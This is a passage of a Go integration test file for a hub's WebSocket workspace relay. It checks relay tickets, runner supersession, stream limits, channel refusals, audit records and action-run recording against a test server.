package workspace_test

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/digitaldrywood/detent/internal/attachment"
	"github.com/digitaldrywood/detent/internal/hubserver"
	"github.com/digitaldrywood/detent/internal/hubserver/claimstore"
	"github.com/digitaldrywood/detent/internal/hubserver/corestore"
	"github.com/digitaldrywood/detent/internal/hubserver/hubapi"
	"github.com/digitaldrywood/detent/internal/hubserver/integration/hubfixture"
	"github.com/digitaldrywood/detent/internal/hubserver/postgres"
	"github.com/digitaldrywood/detent/internal/hubserver/tenantstore"
	"github.com/digitaldrywood/detent/internal/hubserver/workspacehub"
	"github.com/digitaldrywood/detent/internal/hubserver/workspacerelay"
	"github.com/digitaldrywood/detent/internal/providercapacity"
	"github.com/digitaldrywood/detent/internal/runnerauth"
	"github.com/digitaldrywood/detent/internal/testenv"
	"github.com/digitaldrywood/detent/internal/tracker"
	"github.com/digitaldrywood/detent/internal/workspacesession"
)

// The relay is tested against real WebSocket connections on an httptest server
// rather than by calling the handlers: the whole point of the relay protocol is what
// happens between two sockets -- stream ownership, sequencing, acknowledgement,
// supersession and resume -- and none of that is visible from a handler call.

// relayFixture is a hub with workspace sessions enabled, one issue, one
// enrolled runner that reports the read-only surfaces, and one bound workspace.
type relayFixture struct {
	hubfixture.Native
	mu        sync.Mutex
	clock     time.Time
	server    *httptest.Server
	runner    hubfixture.Runner
	workspace string
	lease     tracker.NativeLease
	item      string
	// terminal turns the terminal surface on, in the configuration, in what
	// the runner reports and in what the bind carries.
	terminal bool
	// exec turns the exec surface on the same way. It is off by default
	// because exec is a surface a runner has to offer, exactly as the
	// terminal is: a workspace whose runner never reported it must refuse the
	// channel.
	exec bool
	// readOnly binds the workspace read-only, which is what a workspace on a
	// still-running attempt is. It is the state that refuses exec whatever the
	// runner can serve.
	readOnly bool
	// terminalDisabled reports the terminal capability from the runner while
	// leaving workspaces.terminal.enabled off. It is the one shape that
	// separates "this runner cannot serve a terminal" from "this organization
	// has not turned terminals on", which are two different refusals a person
	// has to be able to tell apart.
	terminalDisabled bool
	// noRecording turns workspaces.terminal.record off, which the terminal contract
	// defaults to on.
	noRecording bool
	// git turns the git surface on the same way. It is off by default so the
	// fixture keeps a workspace whose runner never reported the capability,
	// which is what the channelPermitted refusal is tested against.
	git bool
}

// withTerminal is the fixture option that reports and binds the terminal
// surface as well, and turns workspaces.terminal.enabled on. The terminal is
// the only channel that opens a stream per request (one PTY per open,
// the relay protocol), so it is the only one that can reach the per-connection limit.
func withTerminal(fixture *relayFixture) { fixture.terminal = true }

// withTerminalReportedButDisabled reports the terminal capability and leaves
// the setting off, which is the shape a runner that serves terminals has on an
// organization that has not turned them on.
func withTerminalReportedButDisabled(fixture *relayFixture) {
	fixture.terminal = true
	fixture.terminalDisabled = true
}

// withoutRecording turns workspaces.terminal.record off. A terminal with it off
// is still a terminal; it just leaves nothing behind.
func withoutRecording(fixture *relayFixture) { fixture.noRecording = true }

// withExec is the fixture option that reports and binds the exec surface, so
// the workspace may carry project action runs.
func withExec(fixture *relayFixture) { fixture.exec = true }

// withReadOnlyExec reports exec and then holds the workspace read-only, which
// is the shape a workspace opened on a running attempt has.
func withReadOnlyExec(fixture *relayFixture) {
	fixture.exec = true
	fixture.readOnly = true
}

// withGit reports and requires the git capability, so the workspace serves the
// header's git action group. It goes in `requires` as well as
// in the report, because the claim gate matches `requires` against what the
// runner reported and a workspace that only reported it would still be
// dispatchable to a runner that could not serve it.
func withGit(fixture *relayFixture) { fixture.git = true }

const relayHubClockLag = time.Hour

func newRelayFixture(t *testing.T, options ...func(*relayFixture)) *relayFixture {
	t.Helper()
	fixture := &relayFixture{clock: time.Now().UTC().Truncate(time.Microsecond).Add(-relayHubClockLag)}
	for _, option := range options {
		option(fixture)
	}
	recording := !fixture.noRecording
	f := hubfixture.NewDefaultNative(t, hubserver.Config{
		Workspace: &hubserver.WorkspaceConfig{Enabled: true,
			Terminal: workspacehub.TerminalConfig{
				Enabled: fixture.terminal && !fixture.terminalDisabled,
				Record:  &recording,
			}},
		Clock: func() time.Time {
			fixture.mu.Lock()
			defer fixture.mu.Unlock()
			return fixture.clock
		},
	})
	fixture.Native = f
	policy := hubfixture.Policy()
	hubfixture.ApprovePolicy(t, f.Hub, fixture.Base+"/policy", policy)
	fixture.server = httptest.NewServer(f.Hub.Handler())
	t.Cleanup(fixture.server.Close)

	fixture.runner = hubfixture.PrepareRunner(t, fixture.Native, runnerauth.Read, runnerauth.Collaborate,
		runnerauth.Claim, runnerauth.Heartbeat, runnerauth.Events)
	fixture.runner.Enroll(t)
	fixture.reportCapabilities(t, fixture.capabilities())

	issue := fixture.Create(t, "subject")
	requires := []string{workspacesession.CapabilityFiles}
	if fixture.git {
		requires = append(requires, workspacesession.CapabilityGit)
	}
	fixture.workspace = fixture.open(t, map[string]any{
		"idempotency_key": "ws-1", "work_item_id": string(issue.WorkItemID), "requires": requires,
	})
	fixture.item = fixture.dispatchItem(t)
	fixture.lease = fixture.claim(t)
	fixture.bind(t)
	if fixture.readOnly {
		fixture.markReadOnly(t)
	}
	return fixture
}

// capabilities is what the runner reports and binds with.
func (f *relayFixture) capabilities() workspacesession.Capabilities {
	return workspacesession.Capabilities{
		Files: true, Diff: true, Terminal: f.terminal, Exec: f.exec, Git: f.git,
	}
}

// markReadOnly puts the workspace in the state the workspace session contract gives a workspace
// opened on an attempt that is still running: the person may look at the
// worktree the model is editing and may not type into it.
//
// It writes the column rather than staging a running attempt, because
// read_only is set once at creation and never changed afterwards -- so the row
// this writes is exactly the row the hub would hold, and the alternative would
// be an attempt, a lease and a dispatch to assert one boolean.
func (f *relayFixture) markReadOnly(t *testing.T) {
	t.Helper()
	f.updateWorkspace(t, func(arg *postgres.WorkspaceUpdate) { arg.ReadOnly = true })
}

// reportCapabilities is the runner's heartbeat carrying what it can serve for a
// workspace, beside the provider report.
func (f *relayFixture) reportCapabilities(t *testing.T, capabilities workspacesession.Capabilities) {
	t.Helper()
	report := providercapacity.Report{Provider: "openai", Backend: "codex", AccountAlias: "relay",
		Models: []string{"test-model"}, MaxConcurrent: 4, Availability: "available", ObservedAt: f.at()}
	response := f.Hub.Request(t, http.MethodPost,
		f.Base+"/machines/"+string(f.runner.Binding.MachineID)+"/heartbeat", f.runner.Redemption.Credential,
		map[string]any{
			"display_name": "runner", "capacity": 8, "version": "test", "backend_isolation": f.runner.Redemption.BackendIsolation,
			"provider_reports": []providercapacity.Report{report}, "workspace_capabilities": capabilities,
			"workspace_isolation":    workspacesession.IsolationContainer,
			"capacity_configuration": runnerauth.CapacityConfig{Revision: strings.Repeat("c", 64), LocalLimit: 8, ClientLimit: 8, RuntimeLimit: 8, Manageable: true, ObservedAt: f.at()},
		})
	hubfixture.RequireStatus(t, response, http.StatusOK)
}

func (f *relayFixture) at() time.Time {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.clock
}

func (f *relayFixture) advance(d time.Duration) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.clock = f.clock.Add(d)
}

// open requests a workspace and returns its id.
func (f *relayFixture) open(t *testing.T, body map[string]any) string {
	t.Helper()
	response := f.Hub.Request(t, http.MethodPost, f.Base+"/workspaces", f.Token, body)
	hubfixture.RequireStatus(t, response, http.StatusCreated)
	var session workspacesession.Session
	hubfixture.Decode(t, response, &session)
	return session.ID
}

// dispatchItem is the native issue the hub created to dispatch the workspace.
func (f *relayFixture) dispatchItem(t *testing.T) string {
	t.Helper()
	var page claimstore.CandidatePage
	if err := f.Hub.Repository.ReadTenant(t.Context(), f.Project.OrganizationID, corestore.Serving, func(reader tenantstore.Reader) error {
		var err error
		page, err = reader.CandidatePage(t.Context(), claimstore.CandidateQuery{ProjectID: f.Project.ID, WorkspaceLane: true, AvailableAt: f.at(), Limit: 1})
		return err
	}); err != nil {
		t.Fatal(err)
	}
	if len(page.Items) != 1 {
		t.Fatalf("workspace dispatch candidates=%+v, want one", page.Items)
	}
	return string(page.Items[0].WorkItemID)
}

// claim takes the workspace item's lease for the fixture's runner.
func (f *relayFixture) claim(t *testing.T) tracker.NativeLease {
	t.Helper()
	// Exactly what hubclient.WorkspaceClaimer sends: the workspace capability,
	// which is what the candidate query offers workspace items against,
	// and no local model selection, because a
	// workspace session runs no model.
	response := f.Hub.Request(t, http.MethodPost, f.Base+"/claims", f.runner.Redemption.Credential,
		tracker.NativeClaim{PolicyID: hubfixture.Policy().ID, WorkItemID: tracker.NativeWorkItemID(f.item),
			MachineID: f.runner.Binding.MachineID, SessionID: "relay-session", TTLSeconds: 90, ProtocolMajor: 2,
			Capabilities: []string{"native_issues", "scoped_collaboration", tracker.NativeWorkspaceCapability}})
	hubfixture.RequireStatus(t, response, http.StatusOK)
	var lease tracker.NativeLease
	hubfixture.Decode(t, response, &lease)
	return lease
}

// bind takes the workspace to ready, which is the only state the relay serves.
func (f *relayFixture) bind(t *testing.T) {
	t.Helper()
	identity := map[string]any{"lease_id": f.lease.ID, "fencing_token": strconv.FormatInt(int64(f.lease.FencingToken), 10)}
	body := map[string]any{
		"lease_id": identity["lease_id"], "fencing_token": identity["fencing_token"],
		"capabilities": f.capabilities(),
		"isolation":    workspacesession.IsolationContainer,
	}
	response := f.Hub.Request(t, http.MethodPost,
		f.Base+"/workspaces/"+f.workspace+"/worker/bind", f.runner.Redemption.Credential, body)
	hubfixture.RequireStatus(t, response, http.StatusOK)
	body["state"] = workspacesession.StateReady
	body["head_sha"] = "abc123"
	response = f.Hub.Request(t, http.MethodPost,
		f.Base+"/workspaces/"+f.workspace+"/worker/heartbeat", f.runner.Redemption.Credential, body)
	hubfixture.RequireStatus(t, response, http.StatusOK)
}

// ticket mints a relay ticket for the operator token.
func (f *relayFixture) ticket(t *testing.T) string {
	t.Helper()
	response := f.Hub.Request(t, http.MethodPost,
		f.Base+"/workspaces/"+f.workspace+"/relay-tickets", f.Token, map[string]any{})
	hubfixture.RequireStatus(t, response, http.StatusCreated)
	var minted workspacerelay.TicketResponse
	hubfixture.Decode(t, response, &minted)
	return minted.Ticket
}

// socketURL turns a hub path into the websocket URL of the test server.
func (f *relayFixture) socketURL(path string) string {
	return "ws" + strings.TrimPrefix(f.server.URL, "http") + path
}

func (f *relayFixture) dialPerson(t *testing.T) *relayClient {
	t.Helper()
	ticket := f.ticket(t)
	url := f.socketURL(f.Base + "/workspaces/" + f.workspace + "/relay?ticket=" + ticket)
	client := f.dial(t, url, http.Header{"Authorization": {"Bearer " + f.Token}})
	client.awaitServing()
	return client
}

func (f *relayFixture) dialRunner(t *testing.T) *relayClient {
	t.Helper()
	url := f.socketURL(f.Base + "/workspaces/" + f.workspace + "/worker/relay")
	client := f.dial(t, url, http.Header{
		"Authorization":          {"Bearer " + f.runner.Redemption.Credential},
		"X-Detent-Lease":         {string(f.lease.ID)},
		"X-Detent-Fencing-Token": {strconv.FormatInt(int64(f.lease.FencingToken), 10)},
	})
	client.awaitServing()
	return client
}

func (f *relayFixture) dial(t *testing.T, url string, header http.Header) *relayClient {
	t.Helper()
	ctx := testenv.WaitContext(t, t.Context())
	socket, response, err := websocket.Dial(ctx, url, &websocket.DialOptions{HTTPHeader: header})
	closeRelayDial(response)
	if err != nil {
		t.Fatalf("dial %s: %v", url, err)
	}
	socket.SetReadLimit(workspacerelay.ReadLimit)
	client := &relayClient{t: t, socket: socket}
	t.Cleanup(func() { _ = socket.Close(websocket.StatusNormalClosure, "test over") })
	return client
}

type relayMessage struct {
	kind websocket.MessageType
	data []byte
	err  error
}

type relayClient struct {
	t       *testing.T
	socket  *websocket.Conn
	pending <-chan relayMessage
}

func (c *relayClient) read(ctx context.Context) relayMessage {
	kind, data, err := c.socket.Read(ctx)
	return relayMessage{kind: kind, data: data, err: err}
}

func (c *relayClient) awaitServing() {
	c.t.Helper()
	ctx := testenv.WaitContext(c.t, c.t.Context())
	read := make(chan relayMessage, 1)
	done := make(chan struct{})
	c.t.Cleanup(func() { <-done })
	go func() {
		defer close(done)
		read <- c.read(ctx)
	}()
	c.pending = read
	if err := c.socket.Ping(ctx); err != nil {
		c.t.Fatalf("relay did not start reading frames: %v", err)
	}
}

func (c *relayClient) next(ctx context.Context) relayMessage {
	if c.pending != nil {
		msg := <-c.pending
		c.pending = nil
		return msg
	}
	return c.read(ctx)
}

func (c *relayClient) send(frame workspacesession.Frame) {
	c.t.Helper()
	encoded, err := json.Marshal(frame)
	if err != nil {
		c.t.Fatal(err)
	}
	ctx := testenv.WaitContext(c.t, c.t.Context())
	if err := c.socket.Write(ctx, websocket.MessageText, encoded); err != nil {
		c.t.Fatalf("write frame: %v", err)
	}
}

func (c *relayClient) receive() workspacesession.Frame {
	c.t.Helper()
	v := c.next(testenv.WaitContext(c.t, c.t.Context()))
	if v.err != nil {
		c.t.Fatalf("read frame: %v", v.err)
	}
	if v.kind != websocket.MessageText {
		c.t.Fatalf("frame message type = %v, want text", v.kind)
	}
	var frame workspacesession.Frame
	if err := json.Unmarshal(v.data, &frame); err != nil {
		c.t.Fatalf("decode frame %q: %v", v.data, err)
	}
	return frame
}

func (c *relayClient) expectClosed() {
	c.t.Helper()
	ctx := testenv.WaitContext(c.t, c.t.Context())
	for {
		v := c.next(ctx)
		if v.err != nil {
			return
		}
		if v.kind == websocket.MessageText && json.Valid(v.data) {
			continue
		}
		c.t.Fatalf("expected the socket to close, read %q", v.data)
	}
}

func filesListFrame(path string) workspacesession.Frame {
	payload, err := workspacesession.Encode(workspacesession.FilesRequest{Path: path})
	if err != nil {
		panic(err)
	}
	return workspacesession.Frame{Channel: workspacesession.ChannelFiles, Type: workspacesession.TypeFilesList, Payload: payload}
}

func TestWorkspaceRelayForwardsAFilesRequestAndItsAnswer(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	person.send(filesListFrame("internal"))
	forwarded := runner.receive()
	if forwarded.Channel != workspacesession.ChannelFiles || forwarded.Type != workspacesession.TypeFilesList {
		t.Fatalf("runner received %+v", forwarded)
	}
	// The hub allocates the stream, so the person never chooses an id and a
	// second tab cannot name the first one's stream.
	connection, index, err := workspacesession.ParseStreamID(forwarded.Stream)
	if err != nil || index != 1 || connection == "" {
		t.Fatalf("stream id %q: %v", forwarded.Stream, err)
	}
	if forwarded.Seq != 1 {
		t.Fatalf("runner-bound seq = %d, want 1", forwarded.Seq)
	}
	// The actor is stamped by the hub and never supplied by the client, which
	// is what lets a runner audit what it was asked to do and by whom.
	if forwarded.Actor == nil || forwarded.Actor.PrincipalID == "" || forwarded.Actor.ConnectionID != connection {
		t.Fatalf("actor = %+v, want the hub's stamp for connection %q", forwarded.Actor, connection)
	}

	listed, err := workspacesession.Encode(workspacesession.FilesListed{Path: "internal", Entries: []workspacesession.FilesEntry{{Name: "hubserver", Kind: workspacesession.KindDir}}})
	if err != nil {
		t.Fatal(err)
	}
	runner.send(workspacesession.Frame{Channel: workspacesession.ChannelFiles, Stream: forwarded.Stream, Type: workspacesession.TypeFilesListed, Payload: listed})
	answer := person.receive()
	if answer.Type != workspacesession.TypeFilesListed || answer.Stream != forwarded.Stream || answer.Seq != 1 {
		t.Fatalf("person received %+v", answer)
	}
	// The runner never sees the hub's actor stamp echoed back at the person:
	// it is the hub's own annotation on the runner-bound copy.
	if answer.Actor != nil {
		t.Fatalf("person-bound frame carried an actor: %+v", answer.Actor)
	}
}

// waitFor polls a condition until it holds or the test times out. The relay's
// effects happen on its own goroutines, so a test that asserted immediately
// would be asserting on a race rather than on behaviour.
func waitFor(t *testing.T, condition func() bool) {
	t.Helper()
	testenv.WaitUntil(t, t.Context(), func() error {
		if condition() {
			return nil
		}
		return errors.New("the condition did not hold before the deadline")
	})
}

func TestWorkspaceRelayRefusesASecondUseOfATicket(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	ticket := f.ticket(t)
	url := f.socketURL(f.Base + "/workspaces/" + f.workspace + "/relay?ticket=" + ticket)
	header := http.Header{"Authorization": {"Bearer " + f.Token}}
	first := f.dial(t, url, header)
	_ = first
	ctx := testenv.WaitContext(t, t.Context())
	refused, response, err := websocket.Dial(ctx, url, &websocket.DialOptions{HTTPHeader: header})
	closeRelayDial(response)
	if err == nil {
		_ = refused.Close(websocket.StatusNormalClosure, "unexpected")
		t.Fatal("a ticket is single use; the second connection must be refused")
	}
}

func TestWorkspaceRelayRefusesAnExpiredTicket(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	ticket := f.ticket(t)
	f.advance(workspacesession.TicketLifetime + time.Second)
	url := f.socketURL(f.Base + "/workspaces/" + f.workspace + "/relay?ticket=" + ticket)
	ctx := testenv.WaitContext(t, t.Context())
	refused, response, err := websocket.Dial(ctx, url, &websocket.DialOptions{
		HTTPHeader: http.Header{"Authorization": {"Bearer " + f.Token}},
	})
	closeRelayDial(response)
	if err == nil {
		_ = refused.Close(websocket.StatusNormalClosure, "unexpected")
		t.Fatal("a ticket is worth 30 seconds; an expired one must be refused")
	}
}

func TestWorkspaceRelayRefusesAnUpgradeWithoutATicket(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	ctx := testenv.WaitContext(t, t.Context())
	refused, response, err := websocket.Dial(ctx, f.socketURL(f.Base+"/workspaces/"+f.workspace+"/relay"), &websocket.DialOptions{
		HTTPHeader: http.Header{"Authorization": {"Bearer " + f.Token}},
	})
	closeRelayDial(response)
	if err == nil {
		_ = refused.Close(websocket.StatusNormalClosure, "unexpected")
		t.Fatal("the upgrade carries no CSRF header, so a ticket is the only credential that may open it")
	}
}

func TestWorkspaceRelaySupersedesASecondRunnerConnection(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	first := f.dialRunner(t)
	second := f.dialRunner(t)

	// Two runners answering one workspace would each be serving a different
	// worktree, so the older connection is told exactly why it lost it.
	notice := first.receive()
	var payload workspacesession.ErrorPayload
	if err := json.Unmarshal(notice.Payload, &payload); err != nil {
		t.Fatal(err)
	}
	if payload.Code != workspacesession.CodeSuperseded {
		t.Fatalf("first runner received %+v, want superseded", payload)
	}
	first.expectClosed()

	person := f.dialPerson(t)
	person.send(filesListFrame(""))
	if forwarded := second.receive(); forwarded.Type != workspacesession.TypeFilesList {
		t.Fatalf("the surviving runner received %+v", forwarded)
	}
}

func TestWorkspaceRelayAnswersAnUnknownChannelWithoutClosingTheSocket(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	person.send(workspacesession.Frame{Channel: "agents", Type: "open"})
	answer := person.receive()
	var payload workspacesession.ErrorPayload
	if err := json.Unmarshal(answer.Payload, &payload); err != nil {
		t.Fatal(err)
	}
	if payload.Code != workspacesession.CodeInvalidFrame {
		t.Fatalf("unknown channel answered %+v", payload)
	}
	// A client bug on one frame must not cost a person their session, so the
	// next legal frame still reaches the runner.
	person.send(filesListFrame(""))
	if forwarded := runner.receive(); forwarded.Type != workspacesession.TypeFilesList {
		t.Fatalf("the connection did not survive one bad frame: %+v", forwarded)
	}
}

func TestWorkspaceRelayRefusesAChannelTheWorkspaceDoesNotServe(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	f.dialRunner(t)
	person := f.dialPerson(t)

	// The runner reported files and diff; a terminal is neither offered by
	// the runner nor enabled for the organization, so the channel is refused
	// rather than forwarded to a runner that cannot serve it.
	person.send(workspacesession.Frame{Channel: workspacesession.ChannelTerminal, Type: workspacesession.TypeOpen})
	answer := person.receive()
	var payload workspacesession.ErrorPayload
	if err := json.Unmarshal(answer.Payload, &payload); err != nil {
		t.Fatal(err)
	}
	if payload.Code != workspacesession.CodeForbidden {
		t.Fatalf("terminal channel answered %+v, want forbidden", payload)
	}
}

// terminalOpenFrame is a person's `open` on the terminal channel. The relay protocol
// gives every open its own PTY, so each one is a stream of its own.
func terminalOpenFrame() workspacesession.Frame {
	payload, err := workspacesession.Encode(map[string]any{"cols": 80, "rows": 24})
	if err != nil {
		panic(err)
	}
	return workspacesession.Frame{Channel: workspacesession.ChannelTerminal, Type: workspacesession.TypeOpen, Payload: payload}
}

// errorPayload decodes an error frame, failing the test when the frame is
// something else: a test that reads "want stream_limit" out of a `listed` is
// reporting the wrong thing.
func errorPayload(t *testing.T, frame workspacesession.Frame) workspacesession.ErrorPayload {
	t.Helper()
	if frame.Type != workspacesession.TypeError {
		t.Fatalf("frame %+v is not an error", frame)
	}
	var payload workspacesession.ErrorPayload
	if err := json.Unmarshal(frame.Payload, &payload); err != nil {
		t.Fatal(err)
	}
	return payload
}

func TestWorkspaceRelayEnforcesThePerConnectionStreamLimit(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t, withTerminal)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	// A terminal opens explicitly and every open is its own PTY, so this is
	// the channel the per-connection limit is actually about.
	for index := range workspacesession.MaxStreamsPerConnection {
		person.send(terminalOpenFrame())
		if forwarded := runner.receive(); forwarded.Type != workspacesession.TypeOpen {
			t.Fatalf("stream %d was not forwarded: %+v", index, forwarded)
		}
	}
	person.send(terminalOpenFrame())
	if payload := errorPayload(t, person.receive()); payload.Code != workspacesession.CodeStreamLimit {
		t.Fatalf("the ninth stream answered %+v, want stream_limit", payload)
	}
}

// The sixth dogfood run's stream-accounting defect, in both halves.
//
// A Files client that never names a stream is not asking for a new one: the
// channel is request/response and the connection has one conversation on it.
// The hub used to allocate per request, so the ninth listing on a connection
// was refused with stream_limit and the connection could never list again.
func TestWorkspaceRelayReusesAStreamlessRequestChannelStream(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	// One more round than the per-connection limit, every one of them sent the
	// way the dogfood client sent them: no stream field at all.
	rounds := workspacesession.MaxStreamsPerConnection + 1
	first := ""
	for round := range rounds {
		person.send(filesListFrame("."))
		forwarded := runner.receive()
		if forwarded.Type != workspacesession.TypeFilesList {
			t.Fatalf("round %d answered %+v, want the list forwarded", round+1, forwarded)
		}
		if first == "" {
			first = forwarded.Stream
		}
		if forwarded.Stream != first {
			t.Fatalf("round %d ran on stream %q, want %q", round+1, forwarded.Stream, first)
		}
		// seq is per stream per direction from 1, so a reused stream counts up
		// rather than restarting.
		if forwarded.Seq != int64(round+1) {
			t.Fatalf("round %d had seq %d, want %d", round+1, forwarded.Seq, round+1)
		}
	}
	if _, index, err := workspacesession.ParseStreamID(first); err != nil || index != 1 {
		t.Fatalf("stream id %q: %v", first, err)
	}
}

// A close gives the slot back. Without that the count that refuses the next
// stream is describing streams nobody holds.
func TestWorkspaceRelayReclaimsAClosedStreamTowardTheLimit(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t, withTerminal)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	opened := make([]string, 0, workspacesession.MaxStreamsPerConnection)
	for range workspacesession.MaxStreamsPerConnection {
		person.send(terminalOpenFrame())
		opened = append(opened, runner.receive().Stream)
	}
	person.send(terminalOpenFrame())
	if payload := errorPayload(t, person.receive()); payload.Code != workspacesession.CodeStreamLimit {
		t.Fatalf("the ninth open answered %+v, want stream_limit", payload)
	}

	person.send(workspacesession.Frame{Channel: workspacesession.ChannelTerminal, Stream: opened[0], Type: workspacesession.TypeClose})
	if answer := person.receive(); answer.Type != workspacesession.TypeClosed || answer.Stream != opened[0] {
		t.Fatalf("close answered %+v, want closed on %q", answer, opened[0])
	}
	if forwarded := runner.receive(); forwarded.Type != workspacesession.TypeClose {
		t.Fatalf("the runner was not told to close: %+v", forwarded)
	}

	// The freed slot is usable, and it is a new stream rather than the closed
	// id handed out a second time.
	person.send(terminalOpenFrame())
	forwarded := runner.receive()
	if forwarded.Type != workspacesession.TypeOpen {
		t.Fatalf("the open after a close answered %+v", forwarded)
	}
	if slices.Contains(opened, forwarded.Stream) {
		t.Fatalf("stream %q reuses an id already handed out: %v", forwarded.Stream, opened)
	}
}

func TestWorkspaceRelayClosesEveryConnectionWhenTheWorkspaceEnds(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	runner := f.dialRunner(t)
	person := f.dialPerson(t)

	response := f.Hub.Request(t, http.MethodDelete, f.Base+"/workspaces/"+f.workspace, f.Token, nil)
	hubfixture.RequireStatus(t, response, http.StatusNoContent)
	for _, client := range []*relayClient{person, runner} {
		notice := client.receive()
		var payload workspacesession.ErrorPayload
		if err := json.Unmarshal(notice.Payload, &payload); err != nil {
			t.Fatal(err)
		}
		if payload.Code != workspacesession.CodeWorkspaceClosed {
			t.Fatalf("close notice = %+v, want workspace_closed", payload)
		}
		client.expectClosed()
	}
}

func TestWorkspaceRelayTellsAPersonWhenNoRunnerIsServing(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	person := f.dialPerson(t)
	person.send(filesListFrame(""))
	answer := person.receive()
	var payload workspacesession.ErrorPayload
	if err := json.Unmarshal(answer.Payload, &payload); err != nil {
		t.Fatal(err)
	}
	// An unanswered request is indistinguishable from a slow one, and only
	// the hub knows which this is.
	if payload.Code != workspacesession.CodeStaleExecution {
		t.Fatalf("with no runner attached the person received %+v", payload)
	}
}

func TestWorkspaceRelayWritesAnAuditRowForEveryPersonConnection(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	f.dialRunner(t)
	person := f.dialPerson(t)
	person.send(filesListFrame(""))

	readRows := func() ([]postgres.RelaySession, error) {
		var rows []postgres.RelaySession
		err := f.Hub.Repository.ReadTenant(t.Context(), f.Project.OrganizationID, corestore.Serving, func(reader tenantstore.Reader) error {
			var err error
			rows, err = reader.(postgres.RelayActionReader).RelaySessions(t.Context(), postgres.RelaySessionsInput{OrganizationID: f.Project.OrganizationID, ProjectID: f.Project.ID, WorkspaceID: f.workspace, Limit: 2})
			return err
		})
		return rows, err
	}
	waitFor(t, func() bool { rows, err := readRows(); return err == nil && len(rows) == 1 })
	_ = person.socket.Close(websocket.StatusNormalClosure, "done")
	waitFor(t, func() bool {
		rows, err := readRows()
		return err == nil && len(rows) == 1 && rows[0].ClosedAt != nil && rows[0].BytesIn > 0 && rows[0].CloseReason != ""
	})
}

func TestWorkspaceRelayRefusesARunnerSocketThatIsNotTheWorkspacesOwner(t *testing.T) {
	t.Parallel()
	f := newRelayFixture(t)
	url := f.socketURL(f.Base + "/workspaces/" + f.workspace + "/worker/relay")
	ctx := testenv.WaitContext(t, t.Context())
	refused, response, err := websocket.Dial(ctx, url, &websocket.DialOptions{HTTPHeader: http.Header{
		"Authorization":          {"Bearer " + f.runner.Redemption.Credential},
		"X-Detent-Lease":         {string(f.lease.ID)},
		"X-Detent-Fencing-Token": {strconv.FormatInt(int64(f.lease.FencingToken)+1, 10)},
	}})
	closeRelayDial(response)
	if err == nil {
		_ = refused.Close(websocket.StatusNormalClosure, "unexpected")
		t.Fatal("a stale fencing token must not open the runner relay")
	}
}

// closeRelayDial releases the upgrade response a dial hands back, refused or
// not. Leaving it open leaks the connection back to the transport pool, and a
// test that leaks one per case eventually stops proving anything about the
// server's own limits.
func closeRelayDial(response *http.Response) {
	if response == nil || response.Body == nil {
		return
	}
	response.Body.Close()
}

// The exec channel. The hub forwards it like any
// other channel and it also records it: the run's row is what a person comes
// back to after the tab is closed, and it is the only record a run nobody
// watched leaves.

// action authors one project action and returns it.
func (f *relayFixture) action(t *testing.T, name, command string) workspacesession.Action {
	t.Helper()
	response := f.Hub.Request(t, http.MethodPost, f.Base+"/actions", f.Token,
		map[string]any{"idempotency_key": hubapi.NewID("actkey"), "name": name, "command": command})
	hubfixture.RequireStatus(t, response, http.StatusCreated)
	var authored workspacesession.Action
	hubfixture.Decode(t, response, &authored)
	return authored
}

type projectActionRunReceipt struct {
	RunID string `json:"run_id"`
}

type actionRunRecord struct {
	ID             string
	ActionID       string
	WorkspaceID    string
	Status         string
	Reason         string
	ExitCode       *int
	Output         string
	OutputBytes    int64
	Truncated      bool
	OutputArtifact string
	ClaimedBy      string
	Revision       int64
	StartedAt      *time.Time
	FinishedAt     *time.Time
}

func (f *relayFixture) queuedRun(t *testing.T, action workspacesession.Action) string {
	t.Helper()
	response := f.Hub.Request(t, http.MethodPost,
		f.Base+"/actions/"+action.ID+"/runs", f.Token,
		map[string]any{"idempotency_key": hubapi.NewID("runkey"), "workspace_id": f.workspace})
	hubfixture.RequireStatus(t, response, http.StatusAccepted)
	var receipt projectActionRunReceipt
	hubfixture.Decode(t, response, &receipt)
	return receipt.RunID
}

func (f *relayFixture) runRow(t *testing.T, runID string) actionRunRecord {
	t.Helper()
	var row postgres.ActionRun
	if err := f.Hub.Repository.ReadTenant(t.Context(), f.Project.OrganizationID, corestore.Serving, func(reader tenantstore.Reader) error {
		var err error
		row, err = reader.(postgres.RelayActionReader).ActionRun(t.Context(), postgres.ActionRunInput{OrganizationID: f.Project.OrganizationID, ProjectID: f.Project.ID, ID: runID})
		return err
	}); err != nil {
		t.Fatal(err)
	}
	result := actionRunRecord{
		ID:          row.ID,
		ActionID:    row.ActionID,
		WorkspaceID: row.WorkspaceID,
		Status:      row.Status,
		Reason:      row.Reason,
		OutputBytes: row.OutputContentBytes,
		Truncated:   row.Truncated,
		ClaimedBy:   row.ClaimedBy,
		Revision:    row.Revision,
		StartedAt:   row.StartedAt,
		FinishedAt:  row.FinishedAt,
	}
	if row.ExitCode.Valid {
		code := int(row.ExitCode.Int32)
		result.ExitCode = &code
	}
	if row.OutputObjectKey != nil {
		result.OutputArtifact = f.Base + "/actions/" + row.ActionID + "/runs/" + row.ID + "/output"
		ref := attachment.ArchiveReference{
			Key:              *row.OutputObjectKey,
			SHA256:           row.OutputSha256,
			CompressedSize:   row.OutputBytes,
